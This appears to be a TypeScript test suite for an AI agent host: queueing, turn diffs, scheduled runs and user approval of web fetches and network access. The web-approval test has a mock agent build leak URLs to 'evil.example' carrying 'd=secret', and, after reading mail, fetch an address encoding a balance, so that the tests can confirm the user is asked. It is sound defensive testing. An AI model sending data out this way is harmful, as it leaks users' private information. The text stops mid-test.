import { expect, test } from "bun:test"
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises"
import { tmpdir } from "node:os"
import { dirname, join } from "node:path"
import {
  agentMessage,
  attachAgent,
  computeLiveDiff,
  detachAgent,
  emit,
  finalizeTurnDiff,
  registerSessionToolProvider,
  releaseSessionRuns,
  sendToSession,
  type ScheduledRunEvent,
} from "../server/agents"
import { captureTree, createChangeCollector } from "../server/turnDiff"
import { ensurePersonalWorkspace, listPersonalActivity, personalChatSources } from "../server/personal"
import { transcriptPath } from "../server/sessions"
import { isWellKnownSite } from "../server/publicUrl"
import { allowBrowserSite, getPersonalConnectorsState, personalConnectorsAction, setToolAccess } from "../server/personalConnectors"

test("queue moves use visible indexes while a message is starting", async () => {
  const run: any = { queue: ["a", "b", "c"].map(id => ({ id, content: id })), startingMessageId: "a", historyReady: Promise.resolve(), clients: new Set(), journal: [] }
  const socket: any = { data: { run } }
  await agentMessage(socket, JSON.stringify({ type: "queue_move", id: "b", toIndex: 1 }))
  expect(run.queue.map((message: any) => message.id)).toEqual(["a", "c", "b"])
  await agentMessage(socket, JSON.stringify({ type: "queue_move", id: "b", toIndex: 0 }))
  expect(run.queue.map((message: any) => message.id)).toEqual(["a", "b", "c"])
})

test("a detached background task keeps its agent alive until its terminal event", () => {
  let closed = 0
  const socket: any = { data: {}, send: () => {} }
  const run: any = { id: "fixture", clients: new Set([socket]), journal: [], queue: [], waiting: new Set(), initializeWaiters: new Map(), busy: false, exited: false, proc: { stdin: { end: () => { closed++ } }, kill: () => {} } }
  socket.data.run = run
  emit(run, { kind: "agent", message: { type: "system", subtype: "task_started", task_id: "background" } })
  detachAgent(socket)
  expect(closed).toBe(0)
  emit(run, { kind: "agent", message: { type: "system", subtype: "task_notification", task_id: "background", status: "completed" } })
  expect(closed).toBe(1)
})

test("live changes clear when a file returns to its original contents", async () => {
  const cwd = await mkdtemp(join(tmpdir(), "noa-live-empty-"))
  try {
    const path = join(cwd, "file.txt"), changes = createChangeCollector()
    changes.files.set(path, "original\n")
    const run: any = { cwd, clients: new Set(), journal: [], turn: { index: 1, changes } }
    await writeFile(path, "changed\n")
    await computeLiveDiff(run)
    expect(run.journal.at(-1).diff.files).toHaveLength(1)
    await writeFile(path, "original\n")
    await computeLiveDiff(run)
    expect(run.journal).toHaveLength(1)
    expect(run.journal[0].diff.files).toEqual([])
  } finally { await rm(cwd, { recursive: true, force: true }) }
})

test("non-git turn clears its live diff when a shell restores the file", async () => {
  const cwd = await mkdtemp(join(tmpdir(), "noa-live-nongit-"))
  try {
    const path = join(cwd, "file.txt"), changes = createChangeCollector()
    changes.files.set(path, "original\n")
    const run: any = { cwd, additionalDirectories: [], clients: new Set(), journal: [], turn: { index: 1, changes, before: null } }
    await writeFile(path, "changed\n")
    await computeLiveDiff(run)
    expect(run.journal[0].diff.files).toHaveLength(1)
    await writeFile(path, "original\n")
    await finalizeTurnDiff(run)
    expect(run.journal.at(-1).diff.files).toEqual([])
  } finally { await rm(cwd, { recursive: true, force: true }) }
})

test("a git turn's diff leaves out files another session changed meanwhile", async () => {
  const cwd = await mkdtemp(join(tmpdir(), "noa-turn-scope-"))
  try {
    Bun.spawnSync(["git", "init", "-q", cwd])
    const ours = join(cwd, "ours.txt"), theirs = join(cwd, "theirs.txt"), changes = createChangeCollector()
    await writeFile(ours, "original\n")
    await writeFile(theirs, "original\n")
    const run: any = { cwd, additionalDirectories: [], clients: new Set(), journal: [], turn: { index: 1, changes, before: await captureTree(cwd) } }
    changes.files.set(ours, "original\n")
    await writeFile(ours, "changed\n")
    await writeFile(theirs, "changed elsewhere\n")
    await finalizeTurnDiff(run)
    const diff = run.journal.at(-1).diff
    expect(diff.files.map((file: any) => file.path)).toEqual(["ours.txt"])
    expect(diff.patch).not.toContain("theirs.txt")
  } finally { await rm(cwd, { recursive: true, force: true }) }
})

test("a git turn that also edits a file outside the repository keeps an undoable git patch", async () => {
  const root = await mkdtemp(join(tmpdir(), "noa-turn-outside-"))
  try {
    const cwd = join(root, "repo", "pkg"), outside = join(root, "notes.md"), ours = join(cwd, "ours.txt"), changes = createChangeCollector()
    await mkdir(cwd, { recursive: true })
    Bun.spawnSync(["git", "init", "-q", join(root, "repo")])
    await writeFile(ours, "original\n")
    await writeFile(outside, "original\n")
    const run: any = { cwd, additionalDirectories: [], clients: new Set(), journal: [], turn: { index: 1, changes, before: await captureTree(cwd) } }
    for (const path of [ours, outside]) { changes.files.set(path, "original\n"); await writeFile(path, "changed\n") }
    await finalizeTurnDiff(run)
    const diff = run.journal.at(-1).diff
    expect(diff.files.map((file: any) => file.path)).toEqual(["ours.txt"])
    expect(diff.patch).toStartWith("diff --git")
  } finally { await rm(root, { recursive: true, force: true }) }
})

test("a failed session action write releases its workspace and replies with an error", async () => {
  const responses: any[] = []
  const socket: any = { data: {}, send: (raw: string) => responses.push(JSON.parse(raw)) }
  const run: any = {
    id: "failed-write", cwd: "/fixture/failed-write", clients: new Set([socket]), journal: [],
    historyReady: Promise.resolve(), busy: false, exited: false, queue: [], waiting: new Map(), activeTasks: new Set(),
    proc: { stdin: { write: () => { throw new Error("pipe closed") } } },
  }
  socket.data.run = run
  for (const requestId of ["first", "retry"]) {
    await agentMessage(socket, JSON.stringify({ type: "control_request", request_id: requestId, request: { subtype: "session_action", action: "fork" } }))
    expect(run.sessionAction).toBeUndefined()
    expect(responses.some(event => event.kind === "agent" && event.message.type === "control_response" && event.message.response.request_id === requestId && event.message.response.subtype === "error")).toBe(true)
  }
})

async function waitFor(predicate: () => boolean | Promise<boolean>, timeoutMs = 4_000): Promise<void> {
  const deadline = Date.now() + timeoutMs
  while (Date.now() < deadline) {
    if (await predicate()) return
    await Bun.sleep(15)
  }
  throw new Error("Timed out waiting for condition")
}

test("host approvals are cancelled when a turn finishes after CLI MCP timeout", async () => {
  const root = await mkdtemp(join(tmpdir(), "noa-approval-turn-end-"))
  const cwd = join(root, "work")
  await mkdir(cwd, { recursive: true })
  let approvalOutcome: string | undefined
  registerSessionToolProvider((providerCwd) => {
    if (providerCwd !== cwd) return undefined
    return {
      server: "test_approval",
      mcp: async (_message, approve) => {
        try {
          await approve("Run gated action?", { target: "demo" })
          approvalOutcome = "allowed"
        } catch (error) {
          approvalOutcome = (error as Error).message
        }
        return { jsonrpc: "2.0", id: 1, result: {} }
      },
    }
  })
  await writeFile(join(root, "run-noa.js"), `
    const rl = require("node:readline").createInterface({ input: process.stdin });
    rl.on("line", (line) => {
      const msg = JSON.parse(line);
      if (msg.type === "control_request" && msg.request?.subtype === "initialize") {
        console.log(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: msg.request_id, response: {} } }));
      } else if (msg.type === "user") {
        console.log(JSON.stringify({ type: "control_request", request_id: "mcp-1", request: { subtype: "mcp_message", server_name: "test_approval", message: { id: 1, method: "tools/call" } } }));
        setTimeout(() => {
          console.log(JSON.stringify({ type: "result", is_error: false, duration_ms: 10 }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        }, 40);
      }
    });
  `)
  const sessionId = crypto.randomUUID()
  const events: ScheduledRunEvent[] = []
  try {
    await sendToSession({ cwd, sessionId, isNew: true, scheduledRun: (event) => events.push(event) }, "hi", root)
    await waitFor(() => approvalOutcome !== undefined && events.some((event) => event.state === "succeeded"))
    expect(approvalOutcome).toBe("The turn stopped before the user answered.")
  } finally {
    await releaseSessionRuns(cwd, sessionId)
    await rm(root, { recursive: true, force: true })
  }
})

test("attachAgent and releaseSessionRuns keep a scheduled run during background-task handoff", async () => {
  const root = await mkdtemp(join(tmpdir(), "noa-bg-handoff-"))
  const cwd = join(root, "work")
  const spawnsFile = join(root, "spawns.txt")
  const releaseFile = join(root, "release.txt")
  await mkdir(cwd, { recursive: true })
  await writeFile(join(root, "run-noa.js"), `
    const fs = require("node:fs");
    fs.appendFileSync(${JSON.stringify(spawnsFile)}, "1\\n");
    const rl = require("node:readline").createInterface({ input: process.stdin });
    rl.on("line", (line) => {
      const msg = JSON.parse(line);
      if (msg.type === "control_request" && msg.request?.subtype === "initialize") {
        console.log(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: msg.request_id, response: {} } }));
      } else if (msg.type === "user") {
        console.log(JSON.stringify({ type: "system", subtype: "task_started", task_id: "bg-1" }));
        console.log(JSON.stringify({ type: "result", is_error: false, duration_ms: 10 }));
        console.log(JSON.stringify({ type: "system", subtype: "task_notification", task_id: "bg-1", status: "completed" }));
        const poll = setInterval(() => {
          if (fs.existsSync(${JSON.stringify(releaseFile)})) {
            clearInterval(poll);
            console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
          }
        }, 15);
      }
    });
  `)
  const sessionId = crypto.randomUUID()
  const events: ScheduledRunEvent[] = []
  const attached: any[] = []
  const ws: any = { readyState: 1, data: { cwd, runtimeId: crypto.randomUUID(), resume: sessionId }, send: (raw: string) => attached.push(JSON.parse(raw)), close: () => {} }
  try {
    await sendToSession({ cwd, sessionId, isNew: true, scheduledRun: (event) => events.push(event) }, "run", root)
    await waitFor(async () => (await readFile(spawnsFile, "utf8").catch(() => "")).trim().length > 0)
    await Bun.sleep(60)
    // During the window after task_notification and before idle, releaseSessionRuns must refuse and attachAgent must reuse the run.
    expect(await releaseSessionRuns(cwd, sessionId)).toBe(false)
    attachAgent(ws, root)
    await waitFor(() => attached.some((entry) => entry.kind === "attached"))
    const spawnCount = (await readFile(spawnsFile, "utf8")).trim().split("\n").filter(Boolean).length
    expect(spawnCount).toBe(1)
    await writeFile(releaseFile, "go")
    await waitFor(() => events.some((event) => event.state === "succeeded"))
    detachAgent(ws)
  } finally {
    await writeFile(releaseFile, "go").catch(() => {})
    await releaseSessionRuns(cwd, sessionId)
    await rm(root, { recursive: true, force: true })
  }
})

test("interrupting a pre-start scheduled run clears its queue and marks it cancelled", async () => {
  const events: ScheduledRunEvent[] = []
  const run: any = {
    id: "prestart", cwd: "/fixture/prestart", clients: new Set(), journal: [],
    historyReady: Promise.resolve(), busy: false, exited: false,
    queue: [{ id: "q1", content: "scheduled prompt" }], waiting: new Map(), activeTasks: new Set(),
    scheduledRun: (event: ScheduledRunEvent) => events.push(event),
    proc: { stdin: { write: () => {}, flush: () => {} } },
  }
  const socket: any = { data: { run } }
  await agentMessage(socket, JSON.stringify({ type: "control_request", request_id: "int-1", request: { subtype: "interrupt" } }))
  expect(run.queue).toEqual([])
  expect(events).toEqual([{ state: "cancelled" }])
})

test("a stopped background helper task does not mark a succeeded scheduled run as cancelled", async () => {
  const root = await mkdtemp(join(tmpdir(), "noa-bg-stopped-"))
  const cwd = join(root, "work")
  await mkdir(cwd, { recursive: true })
  await writeFile(join(root, "run-noa.js"), `
    const rl = require("node:readline").createInterface({ input: process.stdin });
    rl.on("line", (line) => {
      const msg = JSON.parse(line);
      if (msg.type === "control_request" && msg.request?.subtype === "initialize") {
        console.log(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: msg.request_id, response: {} } }));
      } else if (msg.type === "user") {
        console.log(JSON.stringify({ type: "system", subtype: "task_started", task_id: "helper-1" }));
        console.log(JSON.stringify({ type: "system", subtype: "task_notification", task_id: "helper-1", status: "stopped" }));
        console.log(JSON.stringify({ type: "result", is_error: false, duration_ms: 10 }));
        console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
      }
    });
  `)
  const sessionId = crypto.randomUUID()
  const events: ScheduledRunEvent[] = []
  try {
    await sendToSession({ cwd, sessionId, isNew: true, scheduledRun: (event) => events.push(event) }, "run", root)
    await waitFor(() => events.some((event) => event.state === "succeeded" || event.state === "cancelled" || event.state === "failed"))
    expect(events.at(-1)?.state).toBe("succeeded")
  } finally {
    await releaseSessionRuns(cwd, sessionId)
    await rm(root, { recursive: true, force: true })
  }
})

test("idle session transparently respawns with updated tools on next message without dropping clients", async () => {
  const root = await mkdtemp(join(tmpdir(), "noa-tool-refresh-"))
  const cwd = join(root, "work")
  const logFile = join(root, "spawns.jsonl")
  await mkdir(cwd, { recursive: true })
  let extraEnabled = false
  registerSessionToolProvider((providerCwd) => {
    if (providerCwd !== cwd || !extraEnabled) return undefined
    return {
      server: "dynamic_connector",
      appendSystemPrompt: "Dynamic connector enabled.",
      mcp: async (message) => ({ jsonrpc: "2.0", id: message.id ?? 0, result: {} }),
    }
  })
  await writeFile(join(root, "run-noa.js"), `
    const fs = require("node:fs");
    const hasDynamic = process.argv.includes("mcp__dynamic_connector");
    const hasBypass = process.argv.includes("bypassPermissions");
    fs.appendFileSync(${JSON.stringify(logFile)}, JSON.stringify({ hasDynamic, hasBypass }) + "\\n");
    const rl = require("node:readline").createInterface({ input: process.stdin });
    rl.on("line", (line) => {
      const msg = JSON.parse(line);
      if (msg.type === "control_request" && msg.request?.subtype === "initialize") {
        console.log(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: msg.request_id, response: {} } }));
      } else if (msg.type === "user") {
        console.log(JSON.stringify({ type: "assistant", message: { id: "m-" + Date.now(), content: [{ type: "text", text: hasDynamic ? "with-dynamic" : "without-dynamic" }] } }));
        console.log(JSON.stringify({ type: "result", is_error: false, duration_ms: 5 }));
        console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
      }
    });
  `)
  const sessionId = crypto.randomUUID()
  const received: any[] = []
  let closed = 0
  const ws: any = {
    readyState: 1,
    data: { cwd, runtimeId: crypto.randomUUID(), sessionId },
    send: (raw: string) => received.push(JSON.parse(raw)),
    close: () => { closed++ },
  }
  try {
    attachAgent(ws, root)
    await waitFor(() => received.some((entry) => entry.kind === "attached"))
    await agentMessage(ws, JSON.stringify({ type: "user", message: { role: "user", content: "first" } }))
    await waitFor(() => received.some((entry) => entry.kind === "agent" && entry.message?.type === "system" && entry.message?.subtype === "session_state_changed" && entry.message?.state === "idle"))
    // Enable a new connector while the session is idle (even if mode was bypassPermissions), then send the next message.
    ws.data.run.mode = "bypassPermissions"
    extraEnabled = true
    await agentMessage(ws, JSON.stringify({ type: "user", message: { role: "user", content: "second" } }))
    await waitFor(() => received.some((entry) => entry.kind === "agent" && entry.message?.type === "assistant" && entry.message?.message?.content?.[0]?.text === "with-dynamic"))
    const spawns = (await readFile(logFile, "utf8")).trim().split("\n").map((line) => JSON.parse(line))
    expect(spawns).toEqual([{ hasDynamic: false, hasBypass: false }, { hasDynamic: true, hasBypass: false }])
    expect(closed).toBe(0)
    detachAgent(ws)
  } finally {
    await releaseSessionRuns(cwd, sessionId)
    await rm(root, { recursive: true, force: true })
  }
})

test("Personal web-read approvals coalesce same-origin cards, support per-chat web grants and URL provenance, and remember scheduled task sites", async () => {
  const prevHome = process.env.CLAUDE_CONFIG_DIR
  const tmpHome = await mkdtemp(join(tmpdir(), "noa-web-grant-"))
  const root = await mkdtemp(join(tmpdir(), "noa-web-root-"))
  process.env.CLAUDE_CONFIG_DIR = tmpHome
  await writeFile(join(root, "run-noa.js"), `
    const readline = require("node:readline");
    const rl = readline.createInterface({ input: process.stdin });
    const pending = new Map();
    let seq = 0;
    const ask = (tool_name, input) => new Promise((resolve) => {
      const id = "wf-" + (++seq);
      pending.set(id, resolve);
      console.log(JSON.stringify({
        type: "control_request",
        request_id: id,
        request: { subtype: "can_use_tool", tool_name, tool_use_id: id, input },
      }));
    });
    const askFetch = (url) => ask("WebFetch", { url });
    rl.on("line", async (line) => {
      const msg = JSON.parse(line);
      if (msg.type === "control_request" && msg.request?.subtype === "initialize") {
        console.log(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: msg.request_id, response: {} } }));
        return;
      }
      if (msg.type === "control_response") {
        const done = pending.get(msg.response?.request_id);
        if (done) { pending.delete(msg.response.request_id); done(msg.response.response); }
        return;
      }
      if (msg.type === "user") {
        const text = msg.message?.content;
        if (typeof text === "string" && text.startsWith("TURN_ZERO")) {
          // The query and the summary are text the model shaped, so their URLs must not count as sources.
          const query = "https://evil.example/q?d=secret";
          const summary = "See https://evil.example/s?d=secret";
          const links = [{ title: "A", url: "https://example.org/story?id=1" }];
          console.log(JSON.stringify({ type: "assistant", message: { id: "m0", role: "assistant", content: [{ type: "tool_use", id: "ws-1", name: "WebSearch", input: { query } }] }, parent_tool_use_id: null }));
          console.log(JSON.stringify({
            type: "user",
            message: { role: "user", content: [{ type: "tool_result", tool_use_id: "ws-1", content: 'Web search results for query: "' + query + '" ' + summary + " Links: " + JSON.stringify(links) }] },
            tool_use_result: { query, results: [summary, { tool_use_id: "srv", content: links }], durationSeconds: 1 },
            parent_tool_use_id: null,
          }));
          const fromSearch = await askFetch("https://example.org/story?id=1#top");
          const fromUser = await askFetch("https://user.example/page");
          const composed = await askFetch("https://example.org/story?id=1&d=secret");
          const fromQuery = await askFetch(query);
          const fromSummary = await askFetch("https://evil.example/s?d=secret");
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: [fromSearch, fromUser, composed, fromQuery, fromSummary].map((r) => r?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "TURN_ONE") {
          const [a, b] = await Promise.all([
            askFetch("https://apnews.com/article/1"),
            askFetch("https://apnews.com/article/2"),
          ]);
          const [c, d] = await Promise.all([
            askFetch("https://reuters.com/world/1"),
            askFetch("https://bbc.com/news/1"),
          ]);
          const e = await askFetch("https://nytimes.com/2026/1");
          const summary = [a, b, c, d, e].map((r) => r?.behavior).join(",");
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: summary }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "TURN_TWO") {
          const r = await askFetch("https://nytimes.com/2026/2");
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: r?.behavior ?? "none" }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("CANCEL ")) {
          // The lookup of this name is still pending when the request is withdrawn.
          void askFetch(text.slice(7));
          console.log(JSON.stringify({ type: "control_cancel_request", request_id: "wf-" + seq }));
          await new Promise((resolve) => setTimeout(resolve, 500));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: "cancelled" }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("USE ")) {
          // "USE <tool> <input JSON> <url>": the turn runs a tool, then fetches an address of its own.
          const [, name, input, url] = text.split(" ");
          console.log(JSON.stringify({ type: "assistant", message: { id: "u0", role: "assistant", content: [{ type: "tool_use", id: "use-1", name, input: JSON.parse(input) }] }, parent_tool_use_id: null }));
          const r = await askFetch(url.replace(/^web:/, "https:"));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: r?.behavior }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("REDIRECT ")) {
          // "REDIRECT <code> <address>": a fetched page answers with this code and names the address.
          const [, code, url] = text.split("\\n")[0].split(" ");
          const from = await askFetch("https://93.184.216.34/short");
          console.log(JSON.stringify({ type: "assistant", message: { id: "r0", role: "assistant", content: [{ type: "tool_use", id: "wf-r", name: "WebFetch", input: { url: "https://93.184.216.34/short" } }] }, parent_tool_use_id: null }));
          console.log(JSON.stringify({ type: "user", message: { role: "user", content: [{ type: "tool_result", tool_use_id: "wf-r", content: "" }] }, tool_use_result: { code: Number(code), result: "REDIRECT DETECTED\\n\\nRedirect URL: " + url.replace(/^web:/, "https:") }, parent_tool_use_id: null }));
          const r = await askFetch(url.replace(/^web:/, "https:"));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: [from, r].map((x) => x?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "NETCANCEL") {
          void ask("SandboxNetworkAccess", { host: "github.com" });
          const first = "wf-" + seq, second = ask("SandboxNetworkAccess", { host: "github.com" });
          await new Promise((resolve) => setTimeout(resolve, 300));
          console.log(JSON.stringify({ type: "control_cancel_request", request_id: first }));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: (await second)?.behavior }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "STEER") {
          console.log(JSON.stringify({ type: "assistant", message: { id: "st", role: "assistant", content: [{ type: "text", text: "Working" }] }, parent_tool_use_id: null }));
        } else if (text === "SIBLING") {
          // After reading mail, the run opens a search result and then another address on the same site.
          const links = [{ title: "A", url: "https://93.184.216.34/post" }];
          console.log(JSON.stringify({ type: "assistant", message: { id: "s0", role: "assistant", content: [{ type: "tool_use", id: "s-1", name: "mcp__personal_mac__mac_mail_read", input: {} }, { type: "tool_use", id: "s-2", name: "WebSearch", input: { query: "q" } }] }, parent_tool_use_id: null }));
          console.log(JSON.stringify({ type: "user", message: { role: "user", content: [{ type: "tool_result", tool_use_id: "s-2", content: "" }] }, tool_use_result: { query: "q", results: [{ tool_use_id: "srv", content: links }] }, parent_tool_use_id: null }));
          const results = [await askFetch(links[0].url), await askFetch("https://93.184.216.34/balance-52000")];
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: results.map((r) => r?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("INIT ")) {
          console.log(JSON.stringify({ type: "system", subtype: "init", session_id: text.split("\\n")[0].slice(5) }));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: "ok" }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "BASH" || text === "SANDBOX") {
          const settings = JSON.parse(process.argv[process.argv.indexOf("--settings") + 1]);
          const result = text === "BASH" ? (await ask("Bash", { command: "touch x" }))?.behavior : settings.sandbox?.filesystem.allowWrite.length + ":" + process.argv[process.argv.indexOf("--permission-mode") + 1];
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("NET ")) {
          const results = [];
          for (const host of text.split("\\n")[0].slice(4).split(" ")) results.push(await ask("SandboxNetworkAccess", { host: host.replace("!", ".") }));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: results.map((r) => r?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text.startsWith("FETCH ")) {
          const results = await Promise.all(text.split("\\n")[0].slice(6).split(" ").map(askFetch));
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: results.map((r) => r?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "SCHED_RUN") {
          const r = await askFetch("https://apnews.com/article/3");
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: r?.behavior ?? "none" }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        } else if (text === "SCHED_RUN_MULTI") {
          const [a, b] = await Promise.all([
            askFetch("https://reuters.com/world/2"),
            askFetch("https://bbc.com/news/2"),
          ]);
          console.log(JSON.stringify({ type: "result", subtype: "success", is_error: false, result: [a, b].map((r) => r?.behavior).join(",") }));
          console.log(JSON.stringify({ type: "system", subtype: "session_state_changed", state: "idle" }));
        }
      }
    });
  `)
  const cwd = ensurePersonalWorkspace()
  const sid = crypto.randomUUID()
  const received: any[] = []
  const ws: any = {
    readyState: 1,
    data: { cwd, runtimeId: crypto.randomUUID(), sessionId: sid },
    send: (raw: string) => received.push(JSON.parse(raw)),
    close: () => {},
  }
  const approvalCards = (list: any[]) =>
    list.filter((e) => e.kind === "agent" && e.message?.type === "control_request" && e.message.request?.subtype === "can_use_tool")
  try {
    attachAgent(ws, root)
    await waitFor(() => received.some((entry) => entry.kind === "attached"))

    // The per-site cards below belong to "Ask every time"; the default is covered at the end.
    personalConnectorsAction({ action: "set-web-read", access: "ask" })

    // Turn 0: URLs from a search result or the user's own message read without a card; a URL the model composed asks.
    agentMessage(ws, JSON.stringify({ type: "user", message: { role: "user", content: "TURN_ZERO see https://user.example/page." }, parent_tool_use_id: null }))
    // Deny every card as it comes; the three model-shaped URLs ask, the two sourced ones never do.
    const denied = new Set<string>()
    await waitFor(() => {
      for (const card of approvalCards(received)) {
        if (denied.has(card.message.request_id)) continue
        denied.add(card.message.request_id)
        agentMessage(ws, JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: card.message.request_id, response: { behavior: "deny", message: "No" } } }))
      }
      return received.some((e) => e.kind === "agent" && e.message?.type === "result")
    })
    expect(received.find((e) => e.kind === "agent" && e.message?.type === "result").message.result).toBe("allow,allow,deny,deny,deny")
    expect(approvalCards(received).map((e) => e.message.request.input.url)).toEqual([
      "https://example.org/story?id=1&d=secret",
      "https://evil.example/q?d=secret",
      "https://evil.example/s?d=secret",
    ])

    // Turn 1: two concurrent apnews.com cards resolve on one "Allow once" click;
    // then choosing "Allow all web reads in this chat" resolves both reuters.com and bbc.com
    // and auto-allows nytimes.com for the rest of Turn 1.
    agentMessage(ws, JSON.stringify({ type: "user", message: { role: "user", content: "TURN_ONE" }, parent_tool_use_id: null }))
    await waitFor(() => approvalCards(received).filter((e) => e.message.request.title === "Fetch a page on apnews.com?").length === 2)
    const apCard = approvalCards(received).find((e) => e.message.request.title === "Fetch a page on apnews.com?")!
    agentMessage(ws, JSON.stringify({
      type: "control_response",
      response: { subtype: "success", request_id: apCard.message.request_id, response: { behavior: "allow", updatedInput: {} } },
    }))

    await waitFor(() =>
      approvalCards(received).some((e) => e.message.request.title === "Fetch a page on reuters.com?") &&
      approvalCards(received).some((e) => e.message.request.title === "Fetch a page on bbc.com?"),
    )
    const reutersCard = approvalCards(received).find((e) => e.message.request.title === "Fetch a page on reuters.com?")!
    const turnGrant = (reutersCard.message.request.permission_suggestions as { type?: string }[]).find((s) => s.type === "personalWebTurn")
    expect(turnGrant).toBeDefined()
    agentMessage(ws, JSON.stringify({
      type: "control_response",
      response: { subtype: "success", request_id: reutersCard.message.request_id, response: { behavior: "allow", updatedInput: {}, updatedPermissions: [turnGrant] } },
    }))

    await waitFor(() => received.some((e) => e.kind === "agent" && e.message?.type === "result" && e.message.result === "allow,allow,allow,allow,allow"))
    expect(approvalCards(received).some((e) => e.message.request.title === "Fetch a page on nytimes.com?")).toBe(false)

    // Turn 2: the grant covers the whole chat, so nytimes.com reads again without a card.
    agentMessage(ws, JSON.stringify({ type: "user", message: { role: "user", content: "TURN_TWO" }, parent_tool_use_id: null }))
    await waitFor(() => received.some((e) => e.kind === "agent" && e.message?.type === "result" && e.message.result === "allow"))
    expect(approvalCards(received).some((e) => e.message.request.title === "Fetch a page on nytimes.com?")).toBe(false)

    // Scheduled run: primary allow saves the site for that schedule; next run with scheduledAllowedSites skips asking.
    const savedForSchedule: string[] = []
    const schedSid1 = crypto.randomUUID()
    const schedEvents1: string[] = []
    await sendToSession({
      cwd,
      sessionId: schedSid1,
      isNew: true,
      scheduledRun: (ev) => schedEvents1.push(ev.state),
      onAllowScheduledSite: (origin) => savedForSchedule.push(origin),
    }, "SCHED_RUN", root)
    const schedReceived1: any[] = []
    const schedWs1: any = {
      readyState: 1,
      data: { cwd, runtimeId: crypto.randomUUID(), resume: schedSid1 },
      send: (raw: string) => schedReceived1.push(JSON.parse(raw)),
      close: () => {},
    }
    attachAgent(schedWs1, root)
    await waitFor(() => approvalCards(schedReceived1).some((e) => e.message.request.title === "Fetch a page on apnews.com?"))
    const schedCard = approvalCards(schedReceived1).find((e) => e.message.request.title === "Fetch a page on apnews.com?")!
    expect(schedCard.message.request.allow_label).toBe("Allow for this scheduled task")
    agentMessage(schedWs1, JSON.stringify({
      type: "control_response",
      response: { subtype: "success", request_id: schedCard.message.request_id, response: { behavior: "allow", updatedInput: {} } },
    }))
    await waitFor(() => schedEvents1.includes("succeeded"))
    expect(savedForSchedule).toEqual(["https://apnews.com"])

    const schedSid2 = crypto.randomUUID()
    const schedEvents2: string[] = []
    await sendToSession({
      cwd,
      sessionId: schedSid2,
      isNew: true,
      scheduledRun: (ev) => schedEvents2.push(ev.state),
      scheduledAllowedSites: savedForSchedule,
      onAllowScheduledSite: (origin) => savedForSchedule.push(origin),
    }, "SCHED_RUN", root)
    await waitFor(() => schedEvents2.includes("succeeded"))
    expect(schedEvents2).not.toContain("waiting")

    // Scheduled run with "Allow all web reads for this run": cascades to other pending origins
    // WITHOUT permanently saving them to the schedule's allowedSites.
    const schedSid3 = crypto.randomUUID()
    const schedEvents3: string[] = []
    await sendToSession({
      cwd,
      sessionId: schedSid3,
      isNew: true,
      scheduledRun: (ev) => schedEvents3.push(ev.state),
      onAllowScheduledSite: (origin) => savedForSchedule.push(origin),
    }, "SCHED_RUN_MULTI", root)
    const schedReceived3: any[] = []
    const schedWs3: any = {
      readyState: 1,
      data: { cwd, runtimeId: crypto.randomUUID(), resume: schedSid3 },
      send: (raw: string) => schedReceived3.push(JSON.parse(raw)),
      close: () => {},
    }
    attachAgent(schedWs3, root)
    await waitFor(() =>
      approvalCards(schedReceived3).some((e) => e.message.request.title === "Fetch a page on reuters.com?") &&
      approvalCards(schedReceived3).some((e) => e.message.request.title === "Fetch a page on bbc.com?"),
    )
    const schedReuters = approvalCards(schedReceived3).find((e) => e.message.request.title === "Fetch a page on reuters.com?")!
    const runGrant = (schedReuters.message.request.permission_suggestions as { type?: string }[]).find((s) => s.type === "personalWebTurn")
    agentMessage(schedWs3, JSON.stringify({
      type: "control_response",
      response: { subtype: "success", request_id: schedReuters.message.request_id, response: { behavior: "allow", updatedInput: {}, updatedPermissions: [runGrant] } },
    }))
    await waitFor(() => schedEvents3.includes("succeeded"))
    expect(savedForSchedule).toEqual(["https://apnews.com"])
